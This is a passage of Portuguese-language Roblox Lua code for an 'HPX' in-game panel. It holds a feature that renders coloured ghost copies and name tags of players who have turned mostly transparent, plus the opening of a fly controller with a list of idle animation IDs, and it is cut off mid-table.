			Caixa = Color3.fromRGB(52, 63, 92), Azul = Color3.fromRGB(37, 99, 235),
			Texto = Color3.new(1, 1, 1), Apagado = Color3.fromRGB(175, 188, 215),
		}
		local rodando = true
		local registros, conexoes, conexoesPlayers, visiveis = {}, {}, {}, {}
		local renderID = "HPX_Ghost_" .. LP.UserId
		local renderLigado = false
		local pasta, gui, funcaoMouse, pararRuntime
		local mouseAnterior = _G.HPX_MouseSobrePainel
		local controller = {}

		local function conectar(sinal, fn, lista)
			local c = sinal:Connect(fn)
			table.insert(lista or conexoes, c)
			return c
		end
		local function desconectar(lista)
			for _, c in ipairs(lista) do c:Disconnect() end
			table.clear(lista)
		end
		local corpo = {
			Head = true, Torso = true, UpperTorso = true, LowerTorso = true,
			LeftArm = true, RightArm = true, LeftLeg = true, RightLeg = true,
			LeftUpperArm = true, LeftLowerArm = true, LeftHand = true,
			RightUpperArm = true, RightLowerArm = true, RightHand = true,
			LeftUpperLeg = true, LeftLowerLeg = true, LeftFoot = true,
			RightUpperLeg = true, RightLowerLeg = true, RightFoot = true,
		}
		local function parteCorpo(obj, character)
			return obj.Parent == character and corpo[(obj.Name:gsub("%s+", ""))] == true
		end
		local function acessorioCabeca(acc)
			local tipo = acc.AccessoryType
			if tipo == Enum.AccessoryType.Hair or tipo == Enum.AccessoryType.Hat
				or tipo == Enum.AccessoryType.Face then return true end
			if tipo == Enum.AccessoryType.Unknown then
				for _, obj in ipairs(acc:GetDescendants()) do
					if obj:IsA("Attachment") and (obj.Name == "HatAttachment"
						or obj.Name == "HairAttachment" or obj.Name == "FaceFrontAttachment"
						or obj.Name == "FaceCenterAttachment") then return true end
				end
			end
			return false
		end
		local function permitido(obj, character)
			if not obj:IsA("BasePart") then return false end
			if obj.Parent == character then return parteCorpo(obj, character) end
			if obj:FindFirstAncestorOfClass("Tool") then return false end
			local acc = obj:FindFirstAncestorOfClass("Accessory")
			return acc ~= nil and acc.Parent == character and acessorioCabeca(acc)
		end
		local function atualizarPeca(original, copia)
			copia.Color = CFG.Intensidade == 100 and CFG.CorFantasma
				or original.Color:Lerp(CFG.CorFantasma, CFG.Intensidade / 100)
			copia.Transparency = CFG.Transparencia / 100
			copia.LocalTransparencyModifier = 0
		end
		local function atualizarTodos()
			for _, info in pairs(registros) do
				for original, copia in pairs(info.partes) do
					if original.Parent and copia.Parent then atualizarPeca(original, copia) end
				end
			end
		end
		local function copiarPeca(original)
			local anterior = original.Archivable
			original.Archivable = true
			local ok, copia = pcall(function() return original:Clone() end)
			original.Archivable = anterior
			if not ok or not copia then return nil end
			for _, obj in ipairs(copia:GetDescendants()) do
				if obj:IsA("LuaSourceContainer") or obj:IsA("JointInstance")
					or obj:IsA("Constraint") or obj:IsA("BodyMover")
					or obj:IsA("Attachment") or obj:IsA("WrapLayer") or obj:IsA("WrapTarget")
					or obj:IsA("SurfaceAppearance") or obj:IsA("ParticleEmitter")
					or obj:IsA("Trail") or obj:IsA("Beam") or obj:IsA("Sound")
					or obj:IsA("BillboardGui") or obj:IsA("SurfaceGui")
					or obj:IsA("Highlight") or obj:IsA("Humanoid") or obj:IsA("Animator")
					or obj:IsA("Decal") or obj:IsA("Texture") then
					obj:Destroy()
				elseif obj:IsA("SpecialMesh") then
					obj.TextureId = ""
					obj.VertexColor = Vector3.new(1, 1, 1)
				end
			end
			if copia:IsA("MeshPart") then copia.TextureID = "" end
			copia.Material = Enum.Material.SmoothPlastic
			copia.Reflectance = 0
			copia.Anchored = true
			copia.CanCollide = false
			copia.CanTouch = false
			copia.CanQuery = false
			copia.CastShadow = false
			copia.Massless = true
			copia.CFrame = original.CFrame
			atualizarPeca(original, copia)
			return copia
		end
		local function criarNome(player, head, modelo)
			local bill = Instance.new("BillboardGui")
			bill.Name = "HPX_GhostName"
			bill.Adornee = head
			bill.Size = UDim2.fromOffset(180, 38)
			bill.StudsOffsetWorldSpace = Vector3.new(0, 2.3, 0)
			bill.AlwaysOnTop = true
			bill.MaxDistance = 100
			bill.Parent = modelo
			local label = Instance.new("TextLabel")
			label.Size = UDim2.fromScale(1, 1)
			label.BackgroundTransparency = 1
			label.Text = player.DisplayName
			label.Font = Enum.Font.GothamBold
			label.TextSize = 14
			label.TextColor3 = TEMA.Texto
			label.TextStrokeTransparency = 0.3
			label.Parent = bill
			return bill
		end
		local function sincronizar(info)
			for original, copia in pairs(info.partes) do
				if original.Parent and copia.Parent then
					copia.CFrame = original.CFrame
					if copia.Size ~= original.Size then copia.Size = original.Size end
				end
			end
		end
		local function atualizarRender()
			local necessario = rodando and next(visiveis) ~= nil
			if necessario and not renderLigado then
				renderLigado = true
				RunService:BindToRenderStep(renderID, Enum.RenderPriority.Character.Value + 2, function()
					if not rodando then return end
					for info in pairs(visiveis) do sincronizar(info) end
				end)
			elseif not necessario and renderLigado then
				renderLigado = false
				RunService:UnbindFromRenderStep(renderID)
			end
		end
		local function criarCopia(info, original)
			if not rodando or registros[info.player] ~= info or not info.observadas[original] then return end
			if info.partes[original] or not original.Parent then return end
			local copia = copiarPeca(original)
			if not copia then return end
			copia.Parent = info.modelo
			info.partes[original] = copia
			if original.Name == "Head" and original.Parent == info.character then
				info.nome = criarNome(info.player, copia, info.modelo)
			end
			conectar(original:GetPropertyChangedSignal("Color"), function()
				if rodando and CFG.Intensidade < 100 and copia.Parent then
					atualizarPeca(original, copia)
				end
			end, info.observadas[original])
		end
		local function mostrar(info, estado)
			if not rodando then return end
			if info.visivel == estado then return end
			if estado then
				if not info.modelo then
					info.modelo = Instance.new("Model")
					info.modelo.Name = "HPX_Ghost_" .. info.player.Name
				end
				for original in pairs(info.observadas) do criarCopia(info, original) end
				if not pasta then
					pasta = Instance.new("Folder")
					pasta.Name = "HPX_Fantasmas"
					pasta.Parent = workspace
				end
				sincronizar(info)
				info.modelo.Parent = pasta
				visiveis[info] = true
			else
				visiveis[info] = nil
				if info.modelo then info.modelo.Parent = nil end
			end
			info.visivel = estado
			atualizarRender()
		end
		local function avaliar(info)
			if not rodando or registros[info.player] ~= info or not info.character.Parent then return end
			local total, ocultas = 0, 0
			for p in pairs(info.corpo) do
				if parteCorpo(p, info.character) then
					total = total + 1
					if math.max(p.Transparency, p.LocalTransparencyModifier) >= CFG.LimiteParte then
						ocultas = ocultas + 1
					end
				end
			end
			if total == 0 then
				info.detectado = false
				mostrar(info, false)
				return
			end
			local percentual = ocultas / total
			if not info.detectado and percentual >= CFG.LimiteAtivar then
				info.detectado = true
			elseif info.detectado and percentual < CFG.LimiteDesativar then
				info.detectado = false
			end
			mostrar(info, info.detectado and CFG.Mostrar)
		end
		local function solicitar(info)
			if not rodando or info.pendente then return end
			info.pendente = true
			task.defer(function()
				info.pendente = false
				if rodando and registros[info.player] == info then avaliar(info) end
			end)
		end
		local function adicionarParte(info, original)
			if not rodando or registros[info.player] ~= info then return end
			if info.observadas[original] or not permitido(original, info.character) then return end
			local lista = {}
			info.observadas[original] = lista
			if parteCorpo(original, info.character) then
				info.corpo[original] = true
				conectar(original:GetPropertyChangedSignal("Transparency"), function() solicitar(info) end, lista)
				conectar(original:GetPropertyChangedSignal("LocalTransparencyModifier"), function() solicitar(info) end, lista)
			end
			if info.visivel then criarCopia(info, original) end
		end
		local function removerParte(info, original)
			if not rodando or registros[info.player] ~= info then return end
			local lista = info.observadas[original]
			if not lista then return end
			desconectar(lista)
			info.observadas[original] = nil
			info.corpo[original] = nil
			local copia = info.partes[original]
			info.partes[original] = nil
			if copia then copia:Destroy() end
			if original.Name == "Head" and info.nome then
				info.nome:Destroy()
				info.nome = nil
			end
			solicitar(info)
		end
		local function limpar(player)
			local info = registros[player]
			if not info then return end
			registros[player] = nil
			visiveis[info] = nil
			desconectar(info.conexoes)
			for _, lista in pairs(info.observadas) do desconectar(lista) end
			if info.modelo then info.modelo:Destroy() end
			atualizarRender()
		end
		local function configurarPersonagem(player, character)
			if not rodando or player.Parent ~= Players or player.Character ~= character then return end
			limpar(player)
			local info = {
				player = player, character = character, modelo = nil,
				partes = {}, observadas = {}, corpo = {}, conexoes = {},
				detectado = false, visivel = false, pendente = false,
			}
			registros[player] = info
			conectar(character.DescendantAdded, function(obj)
				if obj:IsA("BasePart") then
					adicionarParte(info, obj)
					solicitar(info)
				elseif obj:IsA("Attachment") and obj.Parent and obj.Parent:IsA("BasePart") then
					adicionarParte(info, obj.Parent)
				end
			end, info.conexoes)
			conectar(character.DescendantRemoving, function(obj) removerParte(info, obj) end, info.conexoes)
			for _, obj in ipairs(character:GetDescendants()) do
				if obj:IsA("BasePart") then adicionarParte(info, obj) end
			end
			avaliar(info)
		end
		local function configurarPlayer(player)
			if not rodando or conexoesPlayers[player] then return end
			local lista = {}
			conexoesPlayers[player] = lista
			conectar(player.CharacterAdded, function(character)
				task.defer(configurarPersonagem, player, character)
			end, lista)
			conectar(player.CharacterRemoving, function(character)
				local info = registros[player]
				if info and info.character == character then limpar(player) end
			end, lista)
			if player.Character then task.defer(configurarPersonagem, player, player.Character) end
		end
		local function removerPlayer(player)
			limpar(player)
			local lista = conexoesPlayers[player]
			if lista then desconectar(lista); conexoesPlayers[player] = nil end
		end
		function controller.Destroy()
			if not rodando then return end
			rodando = false
			desconectar(conexoes)
			local lista = {}
			for player in pairs(conexoesPlayers) do lista[#lista + 1] = player end
			for _, player in ipairs(lista) do removerPlayer(player) end
			atualizarRender()
			if _G.HPX_MouseSobrePainel == funcaoMouse then _G.HPX_MouseSobrePainel = mouseAnterior end
			if _G.HPX_GhostPopup == controller then _G.HPX_GhostPopup = nil end
			if _G.HPX_AzulStop == pararRuntime then _G.HPX_AzulStop = nil end
			if pasta then pasta:Destroy(); pasta = nil end
			if gui then gui:Destroy(); gui = nil end
			if startup.controller == controller then startup.controller = nil end
		end
		startup.controller = controller

		gui = Instance.new("ScreenGui")
		gui.Name = "HPX_GhostPanel_Popup"
		gui.ResetOnSpawn = false
		gui.IgnoreGuiInset = true
		gui.DisplayOrder = 500
		gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
		gui.Parent = PlayerGui

		local function canto(obj,raio)
			local c = Instance.new("UICorner")
			c.CornerRadius = UDim.new(0,raio)
			c.Parent = obj
		end

		local function texto(parent,valor,tamanho)
			local l = Instance.new("TextLabel")
			l.BackgroundTransparency = 1
			l.Text = valor
			l.Font = Enum.Font.GothamBold
			l.TextSize = tamanho
			l.TextColor3 = TEMA.Texto
			l.TextXAlignment = Enum.TextXAlignment.Left
			l.Parent = parent
			return l
		end

		local painel = Instance.new("Frame")
		painel.Name = "Painel"
		painel.Size = UDim2.fromOffset(300,370)
		painel.AnchorPoint = Vector2.new(1,0.5)
		painel.Position = UDim2.new(1,-20,0.5,0)
		painel.BackgroundColor3 = TEMA.Fundo
		painel.BorderSizePixel = 0
		painel.Active = true
		painel.ClipsDescendants = true
		painel.Parent = gui
		canto(painel,12)

		local borda = Instance.new("UIStroke")
		borda.Color = TEMA.Caixa
		borda.Thickness = 1
		borda.Parent = painel

		local bloqueador = Instance.new("TextButton")
		bloqueador.Size = UDim2.fromScale(1,1)
		bloqueador.BackgroundTransparency = 1
		bloqueador.Text = ""
		bloqueador.Active = true
		-- Block clicks on the panel while leaving mouse locking to Roblox.
		bloqueador.Modal = false
		bloqueador.AutoButtonColor = false
		bloqueador.ZIndex = 1
		bloqueador.Parent = painel

		local topo = Instance.new("Frame")
		topo.Size = UDim2.new(1,0,0,48)
		topo.BackgroundColor3 = TEMA.Secundario
		topo.BorderSizePixel = 0
		topo.Active = true
		topo.ZIndex = 2
		topo.Parent = painel
		canto(topo,12)

		local titulo = texto(topo,"HPX  |  GHOST",15)
		titulo.Position = UDim2.fromOffset(16,0)
		titulo.Size = UDim2.new(1,-65,1,0)
		titulo.ZIndex = 3

		local minimizar = Instance.new("TextButton")
		minimizar.Size = UDim2.fromOffset(30,28)
		minimizar.Position = UDim2.new(1,-40,0,10)
		minimizar.BackgroundColor3 = TEMA.Caixa
		minimizar.Text = "-"
		minimizar.TextColor3 = TEMA.Texto
		minimizar.TextSize = 20
		minimizar.ZIndex = 4
		minimizar.Parent = topo
		canto(minimizar,6)

		-- Bolinha com fantasminha para restaurar o popup
		local abrir = Instance.new("TextButton")
		abrir.Name = "GhostBolinha"
		abrir.Size = UDim2.fromOffset(52, 52)
		abrir.AnchorPoint = Vector2.new(1, 0.5)
		abrir.Position = UDim2.new(1, -20, 0.5, 0)
		abrir.BackgroundColor3 = TEMA.Azul
		abrir.Text = "??"
		abrir.Font = Enum.Font.GothamBold
		abrir.TextSize = 30
		abrir.TextColor3 = TEMA.Texto
		abrir.Visible = false
		abrir.Active = true
		abrir.AutoButtonColor = true
		abrir.Parent = gui
		canto(abrir, 100)

		local bordaBolinha = Instance.new("UIStroke")
		bordaBolinha.Color = TEMA.Texto
		bordaBolinha.Thickness = 1.5
		bordaBolinha.Parent = abrir

		-- O popup e construido apenas durante a ativacao.
		gui.Enabled = false

		conectar(minimizar.MouseButton1Click, function()
			painel.Visible = false
			abrir.Visible = true
		end)

		conectar(abrir.MouseButton1Click, function()
			painel.Visible = true
			abrir.Visible = false
		end)

		--------------------------------------------------
		-- BLOQUEAR CLIQUES
		--------------------------------------------------

		local function dentro(pos,obj)
			if not obj.Visible then return false end

			local p = obj.AbsolutePosition
			local s = obj.AbsoluteSize

			return pos.X >= p.X
				and pos.X <= p.X+s.X
				and pos.Y >= p.Y
				and pos.Y <= p.Y+s.Y
		end

		funcaoMouse = function(pos)
			pos = pos or UIS:GetMouseLocation()
			if rodando and gui and gui.Enabled and (dentro(pos,painel) or dentro(pos,abrir)) then return true end
			if type(mouseAnterior) == "function" then return mouseAnterior(pos) end
			return false
		end

		_G.HPX_MouseSobrePainel = funcaoMouse

		--------------------------------------------------
		-- ARRASTAR
		--------------------------------------------------

		local arrastando = false
		local inicioMouse
		local inicioPos
		local toque

		conectar(topo.InputBegan,function(input)
			if input.UserInputType ~= Enum.UserInputType.MouseButton1
				and input.UserInputType ~= Enum.UserInputType.Touch then
				return
			end

			if dentro(input.Position,minimizar) then return end

			arrastando = true
			inicioMouse = input.Position
			inicioPos = painel.Position
			toque = input.UserInputType == Enum.UserInputType.Touch
				and input or nil
		end)

		conectar(UIS.InputChanged,function(input)
			if not arrastando then return end

			if toque then
				if input ~= toque then return end
			elseif input.UserInputType ~= Enum.UserInputType.MouseMovement then
				return
			end

			local delta = input.Position-inicioMouse

			painel.Position = UDim2.new(
				inicioPos.X.Scale,
				inicioPos.X.Offset+delta.X,
				inicioPos.Y.Scale,
				inicioPos.Y.Offset+delta.Y
			)
		end)

		conectar(UIS.InputEnded,function(input)
			if input.UserInputType == Enum.UserInputType.MouseButton1
				or (toque and input == toque) then
				arrastando = false
				toque = nil
			end
		end)

		--------------------------------------------------
		-- SLIDERS
		--------------------------------------------------

		local function slider(nome,y,minimo,maximo,inicial,callback)
			local area = Instance.new("Frame")
			area.Size = UDim2.new(1,-32,0,53)
			area.Position = UDim2.fromOffset(16,y)
			area.BackgroundTransparency = 1
			area.Active = true
			area.ZIndex = 2
			area.Parent = painel

			local label = texto(area,nome,12)
			label.Size = UDim2.new(1,-65,0,20)
			label.ZIndex = 3

			local valorLabel = texto(area,tostring(inicial),12)
			valorLabel.Size = UDim2.fromOffset(55,20)
			valorLabel.Position = UDim2.new(1,-55,0,0)
			valorLabel.TextXAlignment = Enum.TextXAlignment.Right
			valorLabel.ZIndex = 3

			local trilho = Instance.new("TextButton")
			trilho.Size = UDim2.new(1,-12,0,8)
			trilho.Position = UDim2.fromOffset(6,32)
			trilho.BackgroundColor3 = TEMA.Caixa
			trilho.BorderSizePixel = 0
			trilho.Text = ""
			trilho.AutoButtonColor = false
			trilho.ZIndex = 3
			trilho.Parent = area
			canto(trilho,5)

			local preenchimento = Instance.new("Frame")
			preenchimento.BackgroundColor3 = TEMA.Azul
			preenchimento.BorderSizePixel = 0
			preenchimento.ZIndex = 4
			preenchimento.Parent = trilho
			canto(preenchimento,5)

			local bolinha = Instance.new("TextButton")
			bolinha.Size = UDim2.fromOffset(16,16)
			bolinha.AnchorPoint = Vector2.new(0.5,0.5)
			bolinha.BackgroundColor3 = TEMA.Texto
			bolinha.Text = ""
			bolinha.AutoButtonColor = false
			bolinha.ZIndex = 5
			bolinha.Parent = trilho
			canto(bolinha,8)

			local segurando = false
			local toqueSlider

			local function atualizarPosicao(valor)
				local pct = (valor-minimo)/(maximo-minimo)
				preenchimento.Size = UDim2.fromScale(pct,1)
				bolinha.Position = UDim2.fromScale(pct,0.5)
				valorLabel.Text = tostring(valor)
			end

			atualizarPosicao(inicial)

			local function mudar(x)
				local pct = math.clamp(
					(x-trilho.AbsolutePosition.X)
						/math.max(trilho.AbsoluteSize.X,1),
					0,1
				)

				local valor = math.floor(
					minimo+pct*(maximo-minimo)+0.5
				)

				atualizarPosicao(valor)
				callback(valor)
			end

			local function iniciar(input)
				if input.UserInputType == Enum.UserInputType.MouseButton1
					or input.UserInputType == Enum.UserInputType.Touch then

					segurando = true
					toqueSlider = input.UserInputType ==
						Enum.UserInputType.Touch and input or nil
					mudar(input.Position.X)
				end
			end

			conectar(trilho.InputBegan,iniciar)
			conectar(bolinha.InputBegan,iniciar)

			conectar(UIS.InputChanged,function(input)
				if not segurando then return end

				if toqueSlider then
					if input ~= toqueSlider then return end
				elseif input.UserInputType ~= Enum.UserInputType.MouseMovement then
					return
				end

				mudar(input.Position.X)
			end)

			conectar(UIS.InputEnded,function(input)
				if input.UserInputType == Enum.UserInputType.MouseButton1
					or (toqueSlider and input == toqueSlider) then
					segurando = false
					toqueSlider = nil
				end
			end)
		end

		slider("Transparência",65,0,95,CFG.Transparencia,function(v)
			CFG.Transparencia = v
			atualizarTodos()
		end)

		slider("Intensidade da cor",126,0,100,CFG.Intensidade,function(v)
			CFG.Intensidade = v
			atualizarTodos()
		end)

		--------------------------------------------------
		-- SELETOR HEX
		--------------------------------------------------

		local labelCor = texto(painel,"Cor do fantasma (HEX)",12)
		labelCor.Position = UDim2.fromOffset(16,192)
		labelCor.Size = UDim2.fromOffset(260,22)
		labelCor.ZIndex = 3

		local previa = Instance.new("Frame")
		previa.Size = UDim2.fromOffset(42,36)
		previa.Position = UDim2.fromOffset(16,220)
		previa.BackgroundColor3 = CFG.CorFantasma
		previa.BorderSizePixel = 0
		previa.ZIndex = 3
		previa.Parent = painel
		canto(previa,7)

		local hexBox = Instance.new("TextBox")
		hexBox.Size = UDim2.fromOffset(142,36)
		hexBox.Position = UDim2.fromOffset(68,220)
		hexBox.BackgroundColor3 = TEMA.Secundario
		hexBox.TextColor3 = TEMA.Texto
		hexBox.PlaceholderText = "#78CDFF"
		hexBox.PlaceholderColor3 = TEMA.Apagado
		hexBox.Text = "#" .. CFG.CorFantasma:ToHex():upper()
		hexBox.Font = Enum.Font.GothamBold
		hexBox.TextSize = 14
		hexBox.ClearTextOnFocus = false
		hexBox.BorderSizePixel = 0
		hexBox.Active = true
		hexBox.ZIndex = 3
		hexBox.Parent = painel
		canto(hexBox,7)

		local aplicar = Instance.new("TextButton")
		aplicar.Size = UDim2.fromOffset(64,36)
		aplicar.Position = UDim2.fromOffset(220,220)
		aplicar.BackgroundColor3 = TEMA.Azul
		aplicar.Text = "OK"
		aplicar.TextColor3 = TEMA.Texto
		aplicar.Font = Enum.Font.GothamBold
		aplicar.TextSize = 13
		aplicar.ZIndex = 3
		aplicar.Parent = painel
		canto(aplicar,7)

		local function aplicarHex(codigo)
			codigo = codigo:gsub("%s+","")
				:gsub("#",""):upper()

			if #codigo ~= 6 or codigo:find("[^0-9A-F]") then
				hexBox.TextColor3 = Color3.fromRGB(255,90,90)
				return
			end

			local ok,cor = pcall(function()
				return Color3.fromHex(codigo)
			end)

			if not ok then return end

			CFG.CorFantasma = cor
			previa.BackgroundColor3 = cor
			hexBox.Text = "#"..codigo
			hexBox.TextColor3 = TEMA.Texto

			atualizarTodos()
		end

		conectar(aplicar.MouseButton1Click,function()
			aplicarHex(hexBox.Text)
		end)

		conectar(hexBox.FocusLost,function(enter)
			if enter then aplicarHex(hexBox.Text) end
		end)

		local cores = {
			"#78CDFF",
			"#FF66AA",
			"#AA77FF",
			"#00FF99",
			"#FFFFFF"
		}

		for i,codigo in ipairs(cores) do
			local btn = Instance.new("TextButton")
			btn.Size = UDim2.fromOffset(31,24)
			btn.Position = UDim2.fromOffset(
				16+(i-1)*47,272
			)
			btn.BackgroundColor3 = Color3.fromHex(
				codigo:sub(2)
			)
			btn.Text = ""
			btn.ZIndex = 3
			btn.Parent = painel
			canto(btn,6)

			conectar(btn.MouseButton1Click,function()
				aplicarHex(codigo)
			end)
		end

		--------------------------------------------------
		-- TOGGLE
		--------------------------------------------------

		local toggle = Instance.new("TextButton")
		toggle.Size = UDim2.new(1,-32,0,38)
		toggle.Position = UDim2.fromOffset(16,312)
		toggle.BackgroundColor3 = CFG.Mostrar and TEMA.Azul or TEMA.Caixa
		toggle.Text = CFG.Mostrar and "FANTASMAS: VISÍVEIS" or "FANTASMAS: OCULTOS"
		toggle.Font = Enum.Font.GothamBold
		toggle.TextSize = 12
		toggle.TextColor3 = TEMA.Texto
		toggle.ZIndex = 3
		toggle.Parent = painel
		canto(toggle,8)

		conectar(toggle.MouseButton1Click,function()
			CFG.Mostrar = not CFG.Mostrar

			toggle.Text = CFG.Mostrar
				and "FANTASMAS: VISÍVEIS"
				or "FANTASMAS: OCULTOS"

			toggle.BackgroundColor3 = CFG.Mostrar
				and TEMA.Azul
				or TEMA.Caixa

			for _,info in pairs(registros) do
				mostrar(info,info.detectado and CFG.Mostrar)
			end
		end)

		function controller.Abrir()
			if not rodando then return false end
			gui.Enabled = true
			painel.Visible = true
			abrir.Visible = false
			return true
		end
		function controller.Fechar()
			if not rodando then return false end
			gui.Enabled = false
			return true
		end
		function controller.Alternar()
			if not rodando then return false end
			if gui.Enabled then controller.Fechar() else controller.Abrir() end
			return gui.Enabled
		end
		function controller.EstaAberto()
			return rodando and gui ~= nil and gui.Enabled
		end
		pararRuntime = function() startup.setEnabled(false) end
		_G.HPX_AzulStop = pararRuntime
		_G.HPX_GhostPopup = controller
		conectar(Players.PlayerAdded, configurarPlayer)
		conectar(Players.PlayerRemoving, removerPlayer)
		for _, player in ipairs(Players:GetPlayers()) do configurarPlayer(player) end
		return controller
	end

	-- Desligado, apenas os eventos do botao e do atalho ficam conectados.
	local UIS = game:GetService("UserInputService")
	local botao = script.Parent
	assert(botao and botao:IsA("GuiButton"), "Coloque este LocalScript dentro de FantasmaVerButton.")

	local anterior = _G.HPX_GhostBootstrap
	if type(anterior) == "table" and type(anterior.cancel) == "function" then anterior.cancel() end
	if type(_G.HPX_AzulStop) == "function" then pcall(_G.HPX_AzulStop) end

	local corOriginal = botao.BackgroundColor3
	local corAtiva = Color3.fromRGB(0, 170, 0)
	local startup = { enabled = false, vivo = true, conexoes = {} }
	_G.HPX_GhostBootstrap = startup
	local function ligar(sinal, fn)
		local c = sinal:Connect(fn)
		table.insert(startup.conexoes, c)
		return c
	end
	local function atualizarBotao()
		if not botao.Parent then return end
		botao.BackgroundColor3 = startup.enabled and corAtiva or corOriginal
		botao:SetAttribute("HPXGhostEnabled", startup.enabled)
	end
	function startup.setEnabled(value)
		if not startup.vivo then return end
		local enabled = value == true
		if enabled == startup.enabled then return end
		startup.enabled = enabled
		if enabled then
			local ok, controller = pcall(iniciarFantasma, startup)
			if ok and controller then
				controller.Abrir()
			else
				startup.enabled = false
				if startup.controller then startup.controller.Destroy() end
			end
		elseif startup.controller then
			startup.controller.Destroy()
		end
		atualizarBotao()
	end
	function startup.cancel()
		if not startup.vivo then return end
		startup.vivo = false
		startup.enabled = false
		if startup.controller then startup.controller.Destroy() end
		for _, c in ipairs(startup.conexoes) do c:Disconnect() end
		table.clear(startup.conexoes)
		atualizarBotao()
		if _G.HPX_GhostBootstrap == startup then _G.HPX_GhostBootstrap = nil end
	end
	ligar(botao.Executar.Event, function()
	    startup.setEnabled(not startup.enabled)
	end)
	ligar(botao:GetAttributeChangedSignal("HPXGhostEnabled"), function()
		startup.setEnabled(botao:GetAttribute("HPXGhostEnabled") == true)
	end)
	ligar(script.Destroying, startup.cancel)
	ligar(botao.Destroying, startup.cancel)
	atualizarBotao()

end
local function TZHIPP_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.Movimento.Acoes.CmdVoar.AcaoVoar
    local script = Instance.new("LocalScript")
    script.Name = "AcaoVoar"
    script.Parent = Converted["_CmdVoar"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	print("[Hpxfly] luz.lua carregado; aguardando o botao Voar")

	local function isTouchInput(inputService)
		return inputService.TouchEnabled
			and (not inputService.KeyboardEnabled or inputService.PreferredInput == Enum.PreferredInput.Touch)
	end

	-- The controller is constructed only after a click on the panel's Voar button.
	local function initializeFly(activationButton, startup)
		local FlyController = {}
		local Players = game:GetService("Players")
		local RunService = game:GetService("RunService")
		local UserInputService = game:GetService("UserInputService")
		local TweenService = game:GetService("TweenService")
		local HttpService = game:GetService("HttpService")
		local SoundService = game:GetService("SoundService")
		local TextService = game:GetService("TextService")
		local localPlayer = Players.LocalPlayer
		if not game:IsLoaded() then
			game.Loaded:Wait()
		end
		while not localPlayer do
			task.wait()
			localPlayer = Players.LocalPlayer
		end
		-- Register the running instance only after initialization finishes. A stale
		-- RUNNING flag must not prevent a recreated panel from connecting its button.
		local runtime = {
			killed = false,
			guiOpen = false,
			guiOpenedOnce = false,
			hpxFlyEnabled = false,
			hpxCapturingFlyKey = false,
			fpTweeningOut = false,
			fpCameraGen = 0,
		}
		local function isMainFlyButtonEnabled()
			return not runtime.killed
				and not startup.cancelled
				and startup.enabled
				and runtime.hpxFlyEnabled
				and activationButton
				and activationButton.Parent
				and activationButton:GetAttribute("HPXFlyEnabled") == true
		end
		runtime.fadingTracks = {}
		runtime.suppressBlockDefaultAnimsUntil = 0
		runtime.replicatedIdleSwitchGeneration = 0
		local character = localPlayer.Character or localPlayer.CharacterAdded:Wait()
		local humanoid = character:WaitForChild("Humanoid")
		local rootPart = character:WaitForChild("HumanoidRootPart")
		local animator = humanoid:WaitForChild("Animator")
		if startup.cancelled or not activationButton.Parent then
			return
		end
		if humanoid.RigType ~= Enum.HumanoidRigType.R15 then
			return
		end
		local idleAnimations = {
			ChillLevitate = {
				AnimationId = "rbxassetid://125815409725539",
				Start = 1,
				End = 2.6,
				PlaybackSpeed = 0.5,
			},
			MustacheMark = {
				AnimationId = "rbxassetid://77807262438365",
				Start = 0.1,
				End = 3,
				PlaybackSpeed = 1,
			},
			ZombieMark = { AnimationId = "rbxassetid://75532269733454", Start = 0.1, End = 3, PlaybackSpeed = 1 },
			RelaxedFly = { AnimationId = "rbxassetid://132783162476851", Start = 0.1, End = 5, PlaybackSpeed = 1 },
			TrackSuitMark = {
				AnimationId = "rbxassetid://125313210961391",
				Start = 0.1,
				End = 4,
				PlaybackSpeed = 1,
			},
			LongHairMark = {
				AnimationId = "rbxassetid://101003076314239",
				Start = 0.1,
				End = 4,
				PlaybackSpeed = 1,
			},
			FlaxanMark = { AnimationId = "rbxassetid://108933593456838", Start = 0.1, End = 4, PlaybackSpeed = 1 },
			MasklessMark = {
				AnimationId = "rbxassetid://72952994235315",
				Start = 0.1,
				End = 4,
				PlaybackSpeed = 1,
			},
			ViltrimiteMark = {
				AnimationId = "rbxassetid://124574039035034",
				Start = 0.1,
				End = 5,
				PlaybackSpeed = 1,
			},
			PrisonerMark = {
				AnimationId = "rbxassetid://98385196315632",
				Start = 1,
				End = 4,
				PlaybackSpeed = 0.6,
			},
			TargetMark = {
				AnimationId = "rbxassetid://122741335712327",
				Start = 1,
				End = 5.5,
				PlaybackSpeed = 0.6,
			},
			NoGoggles = { AnimationId = "rbxassetid://77715558557237", Start = 1, End = 5, PlaybackSpeed = 0.7 },
			SheistyMark = {
				AnimationId = "rbxassetid://121605966423204",
				Start = 1,
				End = 3.9,
				PlaybackSpeed = 0.6,
			},
			AnnoyedIdle = {
				AnimationId = "rbxassetid://93326430026112",
				Start = 0.2,
				End = 3,
				PlaybackSpeed = 1.2,
			},
			UpsideDown = { AnimationId = "rbxassetid://100566641677826", Start = 0.1, End = 3, PlaybackSpeed = 1 },
			Conquest = {
				AnimationId = "rbxassetid://91850736796162",
				Start = 0.5,
				End = 2.5,
				PlaybackSpeed = 0.7,
			},
			MohawkMark = {
				AnimationId = "rbxassetid://116733977004098",
				Start = 0.5,
				End = 3.5,
				PlaybackSpeed = 1,
			},
			BulletProofMark = {
				AnimationId = "rbxassetid://95218435498795",
				Start = 0.5,
				End = 3.5,
				PlaybackSpeed = 1,
			},
			Sinisterv3 = {
				AnimationId = "rbxassetid://110525048751383",
				Start = 0.5,
				End = 3.5,
				PlaybackSpeed = 1,
			},
			BaldMark = {
				AnimationId = "rbxassetid://76797102013719",
				Start = 0.5,
				End = 3.5,
				PlaybackSpeed = 1,
			},
			ViltrimiteIdle = {
				AnimationId = "rbxassetid://92901321263182",
				Start = 0.1,
				End = 4,
				PlaybackSpeed = 1,
			},
			Thragg = { AnimationId = "rbxassetid://114708567078493", Start = 0, End = 2, PlaybackSpeed = 0.3 },
			CasualFloat = {
				AnimationId = "rbxassetid://130104867308995",
				Start = 0.1,
				End = 2.8,
				PlaybackSpeed = 0.6,
			},
			Sinister2 = { AnimationId = "rbxassetid://120442396223948", Start = 0.1, End = 2, PlaybackSpeed = 1 },
			BasicIdle = { AnimationId = "rbxassetid://95101792406607", Start = 0.1, End = 2, PlaybackSpeed = 0.3 },
			PreparedIdle = {
				AnimationId = "rbxassetid://74775170766222",
				Start = 0.1,
				End = 3,
				PlaybackSpeed = 0.3,
			},
			MainInvincible = {
